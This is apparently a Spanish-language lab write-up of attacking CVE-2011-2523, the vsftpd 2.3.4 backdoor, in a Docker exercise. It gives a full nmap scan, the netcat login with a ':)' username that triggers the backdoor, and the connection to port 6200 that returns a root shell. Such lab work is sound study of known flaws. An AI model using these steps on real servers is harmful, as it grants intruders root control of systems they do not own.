# Atacando CVE-2011-2523

https://nvd.nist.gov/vuln/detail/cve-2011-2523
https://cwe.mitre.org/data/definitions/78.html

Primero entramos en nuestro contenedor de ataque:

`docker exec -it ssii-pai5-attacker-1 bash`

escaneamos la maquina objetivo:
`nmap -sC -sV -p- --min-rate 1000 -Pn 172.28.5.20 -oN /evidence/01_nmap_discovery.txt`

sC es scripted scan, para recuperar más informacion, sV detecta las versiones de los servicios, -p- es todos los puertos, -Pn ataca un host explicito, -oN para human readable output.
Tarda un rato en ejecutar y devuelve un escaneo completo. Encontramos en concreto:

```
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 172.28.5.10
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      vsFTPd 2.3.4 - secure, fast, stable
|_End of status
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
```

Esta version de vsftpd en concreto tiene un troyano que nos va a dar acceso.

Simplemente hacemos login en ftp con un usuario que incluya :) en el nombre. La contraseña da igual:
```
nc 172.28.5.20 21
220 (vsFTPd 2.3.4)
USER test:)
331 Please specify the password.
PASS test
```

y listo. Escuchando ahora en el 6200:

```
nc 172.28.5.20 6200
id
uid=0(root) gid=0(root)
whoami
root
```
y eah. Bastante facil